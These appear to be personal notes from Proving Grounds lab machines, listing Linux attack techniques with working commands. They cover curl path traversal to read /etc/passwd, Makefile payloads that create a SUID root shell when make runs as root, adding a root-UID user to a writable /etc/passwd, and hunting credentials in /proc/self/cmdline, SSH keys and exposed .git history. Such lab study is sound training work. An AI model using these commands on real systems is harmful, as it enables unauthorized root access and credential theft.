Boolean (PG): It is possible that ssh keys for another user is hidden under the keys folder inside the user's .ssh folder that we have access to, suppose we want to connect locally with these keys:
```
ssh -o "IdentitiesOnly=yes" -i <path_to_key> <user>@ip
```

Clue (PG): By reading the virtual file /proc/self/cmdline on linux, it is possible to read how a process is started using cmdline, and valid credentials might be able to be hunted in this way

Clue (PG): By supplying the path-as-is parameter in curl, curl can be used to exploit path traversal attack, which otherwise can't as curl automatically remove ../ in attempt to normlize the request

```
curl --path-as-is http://<ip>:3000/../../../../../../../../etc/passwd
```

SPX(PG): If you are allowed to perform make as root on a specific directory, it is possible to change the makefile and archive privesc:

```
Payload#1: Making a /bin/bash with SUID bit

printf 'install:\n\t/bin/cp /bin/bash /tmp/rootbash\n\t/bin/chmod 4755 /tmp/rootbash\n' > Makefile
[After making the file]
cd /tmp
./rootbash -p

Payload#2: Directly Reading the flag
printf 'install:\n\t/bin/cat /root/proof.txt' > Makefile
[After making the file, the flag appears in stout]

```

BitForge (PG): If you found that the .git directory is exposed and accessible to you, you may clone it locally and hunt any credentials that appeared in the commits (that include prievious commits, even if they are removed in current commit, you can use git log and git show [commithash] to reveal whats hidden)

Snookums (PG): If we somehow found that we have write permission to `/etc/passwd`, there are multiple ways of obtaining root access:

With Vim / Nano and ssh access:
```
#Simply take out the x in the second column of root entry
Example: root::0:0:root:/root:/bin/sh
su root
```
Without Vim / Nano, or in simple revshell:
```
tail -c1 /etc/passwd | od -c
echo 'lux::0:0:lux:/root:/bin/sh' >> /etc/passwd
tail -1 /etc/passwd
su lux
```
If for some reason, we need ssh in as that user:
```
HASH=$(openssl passwd -1 -salt xyz 'applesauce')
tail -c1 /etc/passwd | od -c
echo 'lux:$HASH:0:0:lux:/root:/bin/sh' >> /etc/passwd
tail -1 /etc/passwd
ssh lux@<targetip> / su lux #When prompted, use applesauce as pw
```